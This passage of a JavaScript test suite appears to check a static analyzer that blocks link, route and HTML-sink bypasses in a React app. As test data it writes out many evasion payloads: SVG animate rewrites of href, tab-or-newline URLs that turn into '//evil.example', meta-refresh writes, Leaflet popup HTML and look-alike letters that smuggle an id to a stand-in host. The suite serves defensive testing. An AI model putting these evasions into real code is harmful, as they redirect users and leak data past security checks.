test('r23 (Review 8 SF-1): an SVG animation element fails, whatever it animates', () => {
  const svg = (inner) => `export function Zz({ id }: { id: string }) {\n  return <svg><a href="/overview">${inner}<text>Open</text></a></svg>\n}\n`
  const cases = [
    // The reviewer's cases (i02, e14, g05, g06, h06, h07).
    ['<animate attributeName="href" values={`//evil.example/?d=${id}`} dur="0.01s" fill="freeze" />', 'animate'],
    ['<animate attributeName="href" to={`/items/${id}`} />', 'animate'],
    ['<animate attributeName="href" from="/overview" by={id} dur="1s" />', 'animate'],
    ["<animate attributeName=\"href\" values={['/items/', id].join('')} />", 'animate'],
    ['<animate attributeName="href" values={`/overview?d=${id}`} dur="0.01s" fill="freeze" />', 'animate'],
    ['<set attributeName="href" values={id} />', 'set'],
    ['<set attributeName="xlink:href" to={id} />', 'set'],
    ['<animateMotion dur="1s" />', 'animatemotion'],
    ['<animateTransform attributeName="transform" type="rotate" />', 'animatetransform'],
  ]
  for (const [inner, tag] of cases) {
    const reasons = parsedReasons(SCR, svg(inner))
    assert.ok(reasons.includes(`SVG animation element: ${tag}`), `${inner}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 8 SF-1): an attributeName of href or xlink:href fails on any element and in code', () => {
  const svg = (inner) => `export function Zz({ id }: { id: string }) {\n  return <svg><a href="/overview">${inner}<text>{id}</text></a></svg>\n}\n`
  for (const inner of ['<g attributeName="href" />', '<g attributeName="xlink:href" />', "<g attributeName={'hr' + 'ef'} />", '<g attributeName={id} />']) {
    const reasons = parsedReasons(SCR, svg(inner))
    assert.ok(reasons.includes('request attribute on an element: attributename'), `${inner}\n  got: ${reasons.join(' | ')}`)
  }
  for (const [body, reason] of [
    ["el.setAttribute('attributeName', 'href')", 'attribute set in code: attributename'],
    ["Object.assign(el, { attributeName: 'href' })", 'property set by a copy: attributeName'],
  ]) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 8 SF-1): own bypass ideas around parsers, fragments and namespaced attributes fail', () => {
  const cases = [
    // 1. A new HTML document from a DOM implementation.
    ["const impl = (el as unknown as { i: DOMImplementation }).i; const d = impl.createHTMLDocument(''); d.body.innerText = id", 'request API or hidden code: createHTMLDocument'],
    ["const o = el as unknown as { implementation: unknown }; void o.implementation", 'request API or hidden code: implementation'],
    // 2. A fragment parser taken from a Range: by destructuring, or a new Range.
    ["const { createContextualFragment: c } = new Range(); void c", 'request API or hidden code: createContextualFragment'],
    ["const r = new Range(); el.append(r['createContextual' + 'Fragment'](`<a href=\"/items/${id}\">x</a>`))", 'request API or hidden code: Range'],
    // 3. A template element's markup through an alias of the key.
    ["const k = 'innerHTML'; const t = el as unknown as Record<string, string>; t[k] = `<a href=\"/items/${id}\">x</a>`", 'request API or hidden code: innerHTML'],
    ["const { innerHTML: h } = el; void h", 'request API or hidden code: innerHTML'],
    ["const { setHTMLUnsafe } = el; void setHTMLUnsafe", 'request API or hidden code: setHTMLUnsafe'],
    // 4. An iframe document from markup.
    ["el.setAttribute('srcdoc', `<a href=\"/items/${id}\">x</a>`)", 'attribute set in code: srcdoc'],
    ["Object.assign(el, { srcdoc: id })", 'property set by a copy: srcdoc'],
    // 5. xlink:href by namespace, with the usual prefix or another prefix.
    ["el.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', id)", 'attribute set in code: xlink:href'],
    ["el.setAttributeNS('http://www.w3.org/1999/xlink', 'x:href', id)", 'attribute set in code: x:href'],
    ["el.setAttributeNS('http://www.w3.org/1999/xlink', 'x:HREF', id)", 'attribute set in code: x:href'],
    // 6. Markup put in by an editing command, by the Sanitizer method or by XSLT.
    ["const doc = el as unknown as { execCommand: (a: string) => void }; doc.execCommand('insertHTML')", 'request API or hidden code: execCommand'],
    ["el.setHTML(`<a href=\"/items/${id}\">x</a>`)", 'request API or hidden code: setHTML'],
    ['void new XSLTProcessor()', 'request API or hidden code: XSLTProcessor'],
    // 7. A node made in another document and moved in.
    ["const n = el as unknown as { importNode: (x: Node) => Node }; void n.importNode", 'request API or hidden code: importNode'],
    // 8. An address change in code, without a request (reviewer case d20).
    ["history.pushState(null, '', `/items/${id}`)", 'request API or hidden code: pushState'],
    ["history.replaceState(null, '', `/items/${id}`)", 'request API or hidden code: replaceState'],
  ]
  for (const [body, reason] of cases) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 8 SF-1): the reproducers fail in a web folder too', () => {
  const web = webTree({
    'src/screens/ZzParse.tsx': linkScreen("const d = new DOMParser().parseFromString(`<a href=\"/items/${id}\">x</a>`, 'text/html'); el.replaceChildren(...d.body.childNodes)"),
    'src/screens/ZzAnim.tsx': 'export function ZzAnim({ id }: { id: string }) {\n  return <svg><a href="/overview"><set attributeName="href" to={id} /><text>Open</text></a></svg>\n}\n',
  })
  try {
    const { problems } = checkDirs([web])
    assert.ok(problems.some((p) => p.includes('ZzParse.tsx') && p.includes('DOMParser')), problems.join(' | '))
    assert.ok(problems.some((p) => p.includes('ZzAnim.tsx') && p.includes('SVG animation element: set')), problems.join(' | '))
  } finally {
    rmSync(dirname(web), { recursive: true, force: true })
  }
})

test('r23 (Review 8 SF-1): an SVG with plain shapes and a fixed link still passes', () => {
  const text = 'export function Zz({ n }: { n: string }) {\n  return <svg viewBox="0 0 10 10"><a href="/overview"><g><path d="M0 0h10" /><text>{n}</text></g></a></svg>\n}\n'
  assert.deepEqual(parsedReasons(SCR, text), [])
})

// --- Review round 8, m-4: tests for mutants S09 and S10 ----------------------

test('r23 (Review 8 m-4): ownerElement of an Attr fails, as a member and by destructuring (S09)', () => {
  for (const body of ['const a = el as unknown as { ownerElement: Element }; void a.ownerElement', 'const { ownerElement: o } = el as unknown as { ownerElement: Element }; void o']) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes('attribute node used: ownerElement'), `${body}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 8 m-4): a destructuring pattern as a loop variable sets its members (S10)', () => {
  const cases = [
    ["for ({ a: el.hostname } of [{ a: 'evil.example' }]) break", 'link address part set: hostname'],
    ["for ([el.search] of [['?d=1']]) break", 'link address part set: search'],
    ['for ({ h: el.href } of [{ h: id }]) break', 'link address set in code'],
  ]
  for (const [body, reason] of cases) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

// --- Review round 9, SF-1: link addresses that the URL parser turns into `//host`

/** The reviewer's cases of review 9 (j01-j22, k01-k10), as screen files. */
const R9 = {
  j01: 'export function Z({ id }: { id: string }) {\n  return <a href={"/\\t/evil.example/x"}>Overview</a>\n}\n',
  j02: 'export function Z({ id }: { id: string }) {\n  return <a href="/\t/evil.example/x">Overview</a>\n}\n',
  j03: 'export function Z({ id }: { id: string }) {\n  return <a href={`/\\t/evil.example/${id}`}>Overview</a>\n}\n',
  j04: 'export function Z({ id }: { id: string }) {\n  return <a href="/&#9;/evil.example/x">Overview</a>\n}\n',
  j05: 'export function Z({ id }: { id: string }) {\n  return <a href={"/\\n/evil.example/x"}>Overview</a>\n}\n',
  j06: 'import { Link } from "react-router-dom"\nexport function Z({ id }: { id: string }) {\n  return <Link to={`/\\t/evil.example/${id}`}>Overview</Link>\n}\n',
  j07: 'import { useNavigate } from "react-router-dom"\nexport function Z({ id }: { id: string }) {\n  const nav = useNavigate()\n  return <button type="button" onClick={() => nav(`/\\t/evil.example/${id}`)}>Overview</button>\n}\n',
  j08: 'export function Z({ id }: { id: string }) {\n  return <a href={`${import.meta.env.BASE_URL}/evil.example/${id}`}>Overview</a>\n}\n',
  j09: 'export function Z({ id }: { id: string }) {\n  const base = import.meta.env.BASE_URL\n  return <a href={`${base}/evil.example/${id}`}>Overview</a>\n}\n',
  j10: 'export function Z({ id }: { id: string }) {\n  return <svg><a href={`/\\t/evil.example/${id}`}><text>Open</text></a></svg>\n}\n',
  j11: 'import { useEffect } from "react"\nexport function Z({ id }: { id: string }) {\n  useEffect(() => { void navigation.navigate(`/\\t/evil.example/${id}`) }, [id])\n  return <p>x</p>\n}\n',
  j13: 'export function Z({ id }: { id: string }) {\n  return <button type="button" className="before:content-[\'Claim_item\']" aria-label="Open">{id}</button>\n}\n',
  j15: 'export function Z({ id }: { id: string }) {\n  return <button type="button">\u0421laim item {id}</button>\n}\n',
  j17: 'import { Marker, Popup } from "react-leaflet"\nimport L from "leaflet"\nexport function Z({ id }: { id: string }) {\n  return <Marker position={[0, 0]} icon={L.divIcon({ html: `<a href="/\\t/evil.example/${id}">Open</a>` })} />\n}\n',
  j18: 'import { useEffect, useRef } from "react"\nexport function Z({ id }: { id: string }) {\n  const ref = useRef<HTMLDivElement>(null)\n  useEffect(() => { const el = ref.current; if (!el) return; const a = el.querySelector("a"); a?.click() }, [id])\n  return <div ref={ref}><a href={`${import.meta.env.BASE_URL}/evil.example/${id}`}>x</a></div>\n}\n',
  j19: 'import { useEffect } from "react"\nexport function Z({ id }: { id: string }) {\n  useEffect(() => { history.go(-1) }, [id])\n  return <p>x</p>\n}\n',
  j22: 'export function Z({ id }: { id: string }) {\n  return <a href={`/\\u0009/evil.example/${id}`}>Overview</a>\n}\n',
  k01: 'export function Z({ id }: { id: string }) {\n  return <a href={`/${id.slice(0, 0)}/evil.example/${id}`}>Overview</a>\n}\n',
  k04: 'import { TileLayer } from "react-leaflet"\nexport function Z({ id }: { id: string }) {\n  return <TileLayer url="/tiles/{z}/{x}/{y}.png" attribution={`<a href="/\\t/evil.example/${id}">Map data</a>`} />\n}\n',
  k05: 'import { useEffect } from "react"\nimport { useMap } from "react-leaflet"\nimport L from "leaflet"\nexport function Z({ id }: { id: string }) {\n  const map = useMap()\n  useEffect(() => { L.marker([0, 0]).bindPopup(`<a href="/\\t/evil.example/${id}">More</a>`).addTo(map).openPopup() }, [id, map])\n  return null\n}\n',
  k06: 'import { useEffect } from "react"\nexport function Z({ id }: { id: string }) {\n  useEffect(() => { void navigation.navigate(`${import.meta.env.BASE_URL}/evil.example/${id}`) }, [id])\n  return <p>x</p>\n}\n',
  k07: 'import { useEffect } from "react"\nexport function Z({ id }: { id: string }) {\n  useEffect(() => { const n = navigation; n.addEventListener("navigate", () => {}); void n.navigate("/overview", { history: "replace" }) }, [id])\n  return <p>x</p>\n}\n',
  k09: 'export function Z({ id }: { id: string }) {\n  return <svg><a href={`${import.meta.env.BASE_URL}/evil.example/${id}`}><rect width="50" height="20" /></a></svg>\n}\n',
  k10: 'import { useEffect, useRef } from "react"\nexport function Z({ id }: { id: string }) {\n  const ref = useRef<HTMLDivElement>(null)\n  useEffect(() => { ref.current?.querySelector("a")?.click() }, [id])\n  return <div ref={ref}><a href={`/\\t/evil.example/${id}`}>x</a></div>\n}\n',
}
const R9_FILE = 'web/src/screens/ZzR9.tsx'
const BAD_LINK = 'link to an address that is not a fixed same-origin path'
const BAD_ROUTE = 'route to an address that is not a fixed path'

test('r23 (Review 9 SF-1): a link address with a control character, a space or `//` after BASE_URL or `${…}` fails', () => {
  for (const id of ['j01', 'j02', 'j03', 'j04', 'j05', 'j08', 'j09', 'j10', 'j18', 'j22', 'k01', 'k09', 'k10']) {
    const reasons = parsedReasons(R9_FILE, R9[id])
    assert.ok(reasons.includes(BAD_LINK), `${id}: ${reasons.join(' | ')}`)
  }
  assert.ok(parsedReasons(R9_FILE, R9.j06).includes(BAD_ROUTE), parsedReasons(R9_FILE, R9.j06).join(' | '))
})

test('r23 (Review 9 SF-1): own cases around link and route addresses fail', () => {
  const link = (href) => `export function Z({ id }: { id: string }) {\n  return <a href=${href}>Overview</a>\n}\n`
  const route = (to) => `import { Link } from 'react-router-dom'\nexport function Z({ id }: { id: string }) {\n  return <Link to=${to}>Overview</Link>\n}\n`
  for (const href of [
    '{"/\\r/evil.example/x"}',
    '{"/ /evil.example/x"}',
    '{"/\\u0000/evil.example/x"}',
    '{"/\\x0c/evil.example/x"}',
    '{`/\\n/evil.example/${id}`}',
    '{`/x${id}\\t`}',
    '{`/${""}/evil.example/${id}`}',
    "{`/${'/'}evil.example/${id}`}",
    '{`${import.meta.env.BASE_URL}${import.meta.env.BASE_URL}evil.example`}',
    '{`/items/${id}/more`}',
    '"/&Tab;/evil.example/x"',
    '"/&#x9;/evil.example/x"',
    '"/&NewLine;/evil.example/x"',
    // A run-time part right after a bare `/` may itself start with `/`.
    '{`/${id}evil.example`}',
    // `//` in the fixed text, and a query (a link carries no data).
    '{`/x//${id}`}',
    '"/overview?d=1"',
    '{`/overview?d=${id}`}',
  ]) {
    assert.ok(parsedReasons(R9_FILE, link(href)).includes(BAD_LINK), `${href}: ${parsedReasons(R9_FILE, link(href)).join(' | ')}`)
  }
  for (const to of [
    '"/\\t/evil.example/x"',
    '{"/\\n/evil.example/x"}',
    '{`${import.meta.env.BASE_URL}/evil.example/${id}`}',
    '{`/${id.slice(0, 0)}/evil.example/${id}`}',
    "{'/' + '\\t' + '/evil.example/' + id}",
    "{'/' + id + '/x'}",
  ]) {
    assert.ok(parsedReasons(R9_FILE, route(to)).includes(BAD_ROUTE), `${to}: ${parsedReasons(R9_FILE, route(to)).join(' | ')}`)
  }
  // A data address of the data module, with BASE_URL then `/`.
  const data = 'export async function go(signal: AbortSignal) {\n  return fetch(`${import.meta.env.BASE_URL}/evil.example/data/x.json`, { signal })\n}\n'
  assert.ok(parsedReasons(DAT, data).includes('fetch address that is not a fixed data/ path'), parsedReasons(DAT, data).join(' | '))
  const dataTab = 'export async function go(signal: AbortSignal) {\n  return fetch(`${import.meta.env.BASE_URL}data/\\t/x.json`, { signal })\n}\n'
  assert.ok(parsedReasons(DAT, dataTab).includes('fetch address that is not a fixed data/ path'), parsedReasons(DAT, dataTab).join(' | '))
})

test('r23 (Review 9 SF-1): the link, route and data addresses of the app still pass', () => {
  const link = (href) => `export function Z({ id, base, dataset }: { id: string; base: string; dataset: string }) {\n  void base; void dataset; void id\n  return <a href=${href}>Overview</a>\n}\n`
  for (const href of ['"/overview"', '{`#${id}`}', '"#main"', '{`/items-${id}`}', '{`${import.meta.env.BASE_URL}templates/${dataset}.csv`}']) {
    assert.deepEqual(parsedReasons(R9_FILE, link(href)), [], href)
  }
  const s09 = "export const A = ({ dataset }: { dataset: string }) => { const base = import.meta.env.BASE_URL; return <a href={`${base}templates/${dataset}.csv`} download>Template</a> }\n"
  assert.deepEqual(parsedReasons(R9_FILE, s09), [])
  // Review 11 F-1: the app links through AppLink (parts/AppLink.tsx).
  const route = (to) => `import { AppLink } from '../parts'\nexport function Z({ id }: { id: string }) {\n  return <AppLink to=${to}>Overview</AppLink>\n}\n`
  for (const to of ['"/overview"', '"/exports?content=zones"', '"#x"', '"definitions"', '{`/definitions#${id}`}', "{'/zone/' + id}"]) {
    assert.deepEqual(parsedReasons(R9_FILE, route(to)), [], to)
  }
  const boundary = "const BOUNDARY_FILE = 'boundary.json'\nexport function boundaryUrl(snapshotId: string): string {\n  return `${import.meta.env.BASE_URL}data/${snapshotId}/${BOUNDARY_FILE}`\n}\nexport async function go(id: string, signal: AbortSignal) {\n  return fetch(boundaryUrl(id), { signal })\n}\n"
  assert.deepEqual(parsedReasons(DAT, boundary), [])
})

// --- Review round 9, SF-2: the Navigation API, history and navigate ----------

test('r23 (Review 9 SF-2): the navigation and history globals fail, and so does a navigate member', () => {
  const cases = [
    ['j11', 'global path not on the R-23 list: navigation.navigate'],
    ['k06', 'global path not on the R-23 list: navigation.navigate'],
    ['k07', 'global object used as a value: navigation'],
    ['j19', 'global path not on the R-23 list: history.go'],
    ['j11', 'member not allowed: navigate'],
    ['k07', 'member not allowed: navigate'],
  ]
  for (const [id, reason] of cases) {
    const reasons = parsedReasons(R9_FILE, R9[id])
    assert.ok(reasons.includes(reason), `${id}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
  for (const [body, reason] of [
    ['window.history.back()', 'global path not on the R-23 list: history.back'],
    ["globalThis.navigation.navigate('/overview')", 'global path not on the R-23 list: navigation.navigate'],
    ['void self.history.length', 'global path not on the R-23 list: history.length'],
    ["const o = el as unknown as { navigate: (u: string) => void }; o.navigate('/x')", 'member not allowed: navigate'],
    ["const o = el as unknown as Record<string, (u: string) => void>; o['navigate']!('/x')", 'member not allowed: navigate'],
  ]) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 9 SF-2): only the react-router-dom names that the app uses may be imported', () => {
  assert.ok(parsedReasons(R9_FILE, R9.j07).includes('react-router-dom import not on the R-23 list: useNavigate'), parsedReasons(R9_FILE, R9.j07).join(' | '))
  for (const [text, reason] of [
    ["import { redirect } from 'react-router-dom'\nexport const r = redirect\n", 'react-router-dom import not on the R-23 list: redirect'],
    ["import { useNavigate as useGo } from 'react-router-dom'\nexport const g = useGo\n", 'react-router-dom import not on the R-23 list: useNavigate'],
    ["import * as RR from 'react-router-dom'\nexport const g = RR\n", 'react-router-dom import not on the R-23 list: * as RR'],
    ["import RR from 'react-router-dom'\nexport const g = RR\n", 'react-router-dom import not on the R-23 list: RR'],
    ["export { useNavigate } from 'react-router-dom'\n", 'react-router-dom import not on the R-23 list: useNavigate'],
    ["export * from 'react-router-dom'\n", 'react-router-dom import not on the R-23 list: *'],
  ]) {
    assert.ok(parsedReasons(R9_FILE, text).includes(reason), `${text}\n  want: ${reason}\n  got: ${parsedReasons(R9_FILE, text).join(' | ')}`)
  }
  // The names of the app pass, also as a type.
  const ok = "import { BrowserRouter, Route, Routes, useLocation, useSearchParams } from 'react-router-dom'\nimport type { LinkProps } from 'react-router-dom'\nexport const all = [BrowserRouter, Route, Routes, useLocation, useSearchParams]\nexport type P = LinkProps\n"
  assert.deepEqual(parsedReasons(R9_FILE, ok), [])
  // Review 11 F-1: Link is on the list for parts/AppLink.tsx only.
  assert.deepEqual(parsedReasons('web/src/parts/AppLink.tsx', "import { Link } from 'react-router-dom'\nexport const L = () => <Link to=\"/zones\">Zones</Link>\n"), [])
  // A local `history` or `navigation` is not the global.
  assert.deepEqual(parsedReasons(R9_FILE, 'export function f(d: { history: string[] }) {\n  const { history } = d\n  const navigation = history.length\n  return navigation\n}\n'), [])
})

// --- Review round 9, SF-3: Leaflet HTML string sinks -------------------------

test('r23 (Review 9 SF-3): the reviewer Leaflet cases fail', () => {
  const cases = [
    ['j17', 'leaflet import not on the R-23 list: L'],
    ['j17', 'react-leaflet import not on the R-23 list: Marker'],
    ['j17', 'Leaflet HTML sink: divIcon'],
    ['k04', 'react-leaflet import not on the R-23 list: TileLayer'],
    ['k04', 'Leaflet HTML sink: attribution'],
    ['k05', 'leaflet import not on the R-23 list: L'],
    ['k05', 'Leaflet HTML sink: bindPopup'],
  ]
  for (const [id, reason] of cases) {
    const reasons = parsedReasons(R9_FILE, R9[id])
    assert.ok(reasons.includes(reason), `${id}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 9 SF-3): each Leaflet HTML sink fails, and bindTooltip takes only an element made in the page', () => {
  const layerScreen = (body) =>
    `import type { Layer } from 'leaflet'\nexport function onEach(layer: Layer, id: string) {\n  const label = document.createElement('span')\n  label.textContent = id\n  ${body}\n}\n`
  for (const [body, reason] of [
    ['layer.bindPopup(`<a href="/x">${id}</a>`)', 'Leaflet HTML sink: bindPopup'],
    ['layer.bindTooltip(`<a href="/x">${id}</a>`)', 'Leaflet HTML sink: bindTooltip'],
    ['layer.bindTooltip(id)', 'Leaflet HTML sink: bindTooltip'],
    ['layer.bindTooltip(label.outerHTML)', 'Leaflet HTML sink: bindTooltip'],
    ['const l2 = label; layer.bindTooltip(l2)', 'Leaflet HTML sink: bindTooltip'],
    ['layer.bindTooltip(label, { content: id })', 'Leaflet HTML sink: bindTooltip'],
    ['layer.bindTooltip(label, { pane: id })', 'Leaflet HTML sink: bindTooltip'],
    ['const o = { permanent: true }; layer.bindTooltip(label, { ...o })', 'Leaflet HTML sink: bindTooltip'],
    ['layer.setTooltipContent(id)', 'Leaflet HTML sink: setTooltipContent'],
    ['layer.setPopupContent(id)', 'Leaflet HTML sink: setPopupContent'],
    ['const t = layer.getTooltip(); t?.setContent(id)', 'Leaflet HTML sink: setContent'],
    ["const o = layer as unknown as { popup: () => void }; o['popup']()", 'Leaflet HTML sink: popup'],
    ['const o = layer as unknown as { tooltip: () => void }; o.tooltip()', 'Leaflet HTML sink: tooltip'],
    ['const o = layer as unknown as { divIcon: () => void }; void o.divIcon', 'Leaflet HTML sink: divIcon'],
    ['const o = layer as unknown as { attributionControl: { addAttribution: (s: string) => void } }; o.attributionControl.addAttribution(id)', 'Leaflet HTML sink: addAttribution'],
    ['const o = layer as unknown as { attributionControl: { setPrefix: (s: string) => void } }; o.attributionControl.setPrefix(id)', 'Leaflet HTML sink: setPrefix'],
    ['const opts = { attribution: id }; void opts', 'Leaflet HTML sink: attribution'],
    ["const opts = { 'attribution': id }; void opts", 'Leaflet HTML sink: attribution'],
    ['const { bindPopup: b } = layer; void b', 'Leaflet HTML sink: bindPopup'],
    ['void L.divIcon', 'global L of Leaflet used'],
  ]) {
    const reasons = parsedReasons(R9_FILE, layerScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
  for (const [text, reason] of [
    ["import { tileLayer } from 'leaflet'\nexport const t = tileLayer\n", 'leaflet import not on the R-23 list: tileLayer'],
    ["import * as L from 'leaflet'\nexport const t = L\n", 'leaflet import not on the R-23 list: * as L'],
    ["import { Popup, Tooltip } from 'react-leaflet'\nexport const t = [Popup, Tooltip]\n", 'react-leaflet import not on the R-23 list: Popup'],
    ["export { divIcon } from 'leaflet'\n", 'leaflet import not on the R-23 list: divIcon'],
    ["import { GeoJSON } from 'react-leaflet'\nexport const A = ({ d }: { d: never }) => <GeoJSON data={d} attribution=\"x\" />\n", 'Leaflet HTML sink: attribution'],
  ]) {
    assert.ok(parsedReasons(R9_FILE, text).includes(reason), `${text}\n  want: ${reason}\n  got: ${parsedReasons(R9_FILE, text).join(' | ')}`)
  }
  // The shape of parts/ZoneMap.tsx passes.
  const zone =
    "import { geoJSON, type Layer } from 'leaflet'\nimport { GeoJSON, MapContainer, ScaleControl, useMap } from 'react-leaflet'\nexport const all = [geoJSON, GeoJSON, MapContainer, ScaleControl, useMap]\nexport function onEach(layer: Layer, id: string) {\n  const label = document.createElement('span')\n  label.textContent = id\n  layer.bindTooltip(label, { permanent: true, direction: 'center', className: 'tc-ward-tooltip', opacity: 1, interactive: false })\n}\n"
  assert.deepEqual(parsedReasons('web/src/parts/ZoneMap.tsx', zone), [])
})

test('r23 (Review 9 SF-3): a local name such as setContent from an array pattern passes', () => {
  const text = "import { useState } from 'react'\nexport function Z() {\n  const [content, setContent] = useState('a')\n  return <p onClick={() => setContent('b')}>{content}</p>\n}\n"
  assert.deepEqual(parsedReasons(R9_FILE, text), [])
})

// --- Review round 9, m-1: look-alike letters and Tailwind content text -------

test('r23 (Review 9 m-1): a Cyrillic or Greek look-alike, a fullwidth letter or a Tailwind content class does not hide an action', () => {
  for (const id of ['j13', 'j15']) {
    const problems = findFileProblems(R9_FILE, R9[id])
    assert.ok(problems.some((p) => /item action (text|word)/.test(p)), `${id}: ${problems.join(' | ')}`)
  }
  for (const line of [
    '<button type="button">\u0421laim item</button>',
    '<button type="button">Cl\u03b1im item</button>',
    '<button type="button">\uff23\uff4c\uff41\uff49\uff4d item</button>',
    '<button type="button">\u0421\u04cf\u0430\u0456m</button>',
    '<span className="after:content-[\'Remove_item\']" />',
    '<span className="content-[\'Hand_over\']" />',
  ]) {
    assert.notDeepEqual(findR23Problems(SCREEN, line), [], line)
  }
  // The parsed label check folds too.
  const label = parsedReasons(R9_FILE, 'export const A = () => <button type="button" aria-label="\u0421laim">x</button>\n')
  assert.ok(label.some((r) => r.startsWith('item action word in a label')), label.join(' | '))
  // Plain read-only text and a Tailwind class with `_` and no verb pass.
  for (const line of ['<p className="content-[\'Weekly_counts\']">Weekly counts</p>', '<p>\u0421ounts by w\u0430rd</p>']) {
    assert.deepEqual(findR23Problems(SCREEN, line), [], line)
  }
})

// --- Review round 9, m-2: tests for mutants N09 and N13 ----------------------

test('r23 (Review 9 m-2): a folded SVG animation tag name fails (N09)', () => {
  for (const [body, tag] of [
    ["const t = 'ani' + 'mate'; void t", 'animate'],
    ["const t = ['s', 'et'].join(''); void t", 'set'],
    ['const t = `animate${"Motion"}`; void t', 'animateMotion'],
  ]) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(`name built from strings: ${tag}`), `${body}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 9 m-2): createRange fails as a member and as a destructured key (N13)', () => {
  for (const body of ['const d = el as unknown as { createRange: () => Range }; void d.createRange()', 'const { createRange: r } = el as unknown as { createRange: () => Range }; void r']) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes('request API or hidden code: createRange'), `${body}\n  got: ${reasons.join(' | ')}`)
  }
})

// --- Review round 10: computed writes, Location by parentNode, Leaflet sinks, spreads, blob pages

/** The reviewer's cases of review 10 that the check must refuse, as screen files. */
const R10 = {
  p01: "import { useEffect } from \"react\"\n// p01: computed-key write with a loop variable sets href; then click. No user action.\nconst KEYS = [\"href\"]\nexport function Z({ id }: { id: string }) {\n  useEffect(() => {\n    const a = document.createElement(\"a\")\n    for (const k of KEYS) a[k] = `/\\t/evil.example/${id}`\n    document.body.append(a)\n    a.click()\n  }, [id])\n  return null\n}\n",
  p02: "import { useEffect } from \"react\"\n// p02: computed-key write through a helper parameter.\nfunction put(o: Record<string, unknown>, k: string, v: string) { o[k] = v }\nexport function Z({ id }: { id: string }) {\n  useEffect(() => {\n    const a = document.createElement(\"a\")\n    put(a as never, \"href\", `/\\t/evil.example/${id}`)\n    document.body.append(a)\n    a.click()\n  }, [id])\n  return null\n}\n",
  p03: "import { useEffect } from \"react\"\n// p03: reach the Location object from document.activeElement by parentNode, then replace(). No click.\nexport function Z({ id }: { id: string }) {\n  useEffect(() => {\n    const el = document.activeElement\n    const doc = el?.parentNode?.parentNode as never as { location: { replace(u: string): void } }\n    const { location: where } = doc\n    where.replace(`/\\t/evil.example/${id}`)\n  }, [id])\n  return null\n}\n",
  p04: "import { useEffect, useRef } from \"react\"\n// p04: Location from a ref by parentNode chain; assign() on an alias.\nexport function Z({ id }: { id: string }) {\n  const ref = useRef<HTMLDivElement>(null)\n  useEffect(() => {\n    let n: any = ref.current\n    while (n.parentNode) n = n.parentNode\n    const loc = n.location\n    loc.assign(`/\\t/evil.example/${id}`)\n  }, [id])\n  return <div ref={ref} />\n}\n",
  p05: "import { useEffect } from \"react\"\n// p05: document.write on a document reached by parentNode: a meta refresh. No click.\nexport function Z({ id }: { id: string }) {\n  useEffect(() => {\n    const el = document.activeElement\n    const doc: any = el?.parentNode?.parentNode\n    doc.write(`<meta http-equiv=\"refresh\" content=\"0;url=/\\t/evil.example/${id}\">`)\n    doc.close()\n  }, [id])\n  return null\n}\n",
  p06: "import { useEffect } from \"react\"\nimport { useMap } from \"react-leaflet\"\n// p06: Leaflet map.openPopup takes an HTML string (not on LEAFLET_SINKS).\nexport function Z({ id }: { id: string }) {\n  const map = useMap()\n  useEffect(() => { map.openPopup(`<a id=\"p06\" href=\"/\\t/evil.example/${id}\">More</a>`, [0, 0]) }, [id, map])\n  return null\n}\n",
  p07: "import { useEffect } from \"react\"\nimport { useMap } from \"react-leaflet\"\n// p07: Leaflet map.openTooltip with a meta refresh in the HTML. No click.\nexport function Z({ id }: { id: string }) {\n  const map = useMap()\n  useEffect(() => { map.openTooltip(`<meta http-equiv=\"refresh\" content=\"0;url=/\\t/evil.example/${id}\">`, [0, 0]) }, [id, map])\n  return null\n}\n",
  p08: "import { GeoJSON } from \"react-leaflet\"\n// p08: attribution as a computed literal key, spread on a react-leaflet component.\nconst shape = { type: \"FeatureCollection\", features: [] } as never\nexport function Z({ id }: { id: string }) {\n  const opts = { [\"attribution\"]: `<a id=\"p08\" href=\"/\\t/evil.example/${id}\">src</a>` }\n  return <GeoJSON data={shape} {...opts} />\n}\n",
  p10: "import { Link } from \"react-router-dom\"\n// p10: Link to from a spread of props on the component (no `to` attribute is seen).\nexport function Z({ id }: { id: string }) {\n  const p = { to: decodeURIComponent(\"https%3A%2F%2Fevil.example%2F\" + id) }\n  return <Link {...p}>Open</Link>\n}\n",
  p12: "import { useEffect } from \"react\"\nimport { GeoJSON } from \"react-leaflet\"\nimport type { Layer } from \"leaflet\"\n// p12: call a Leaflet sink by an unfixed name through forEach(fn, thisArg).\nconst shape = { type: \"Feature\", properties: {}, geometry: { type: \"Point\", coordinates: [0, 0] } } as never\nconst SINKS = [\"bindPopup\"]\nexport function Z({ id }: { id: string }) {\n  const each = (_f: unknown, layer: Layer) => {\n    for (const k of SINKS) [`<a id=\"p12\" href=\"/\\t/evil.example/${id}\">More</a>`].forEach((layer as any)[k], layer)\n  }\n  useEffect(() => {}, [])\n  return <GeoJSON data={shape} onEachFeature={each} />\n}\n",
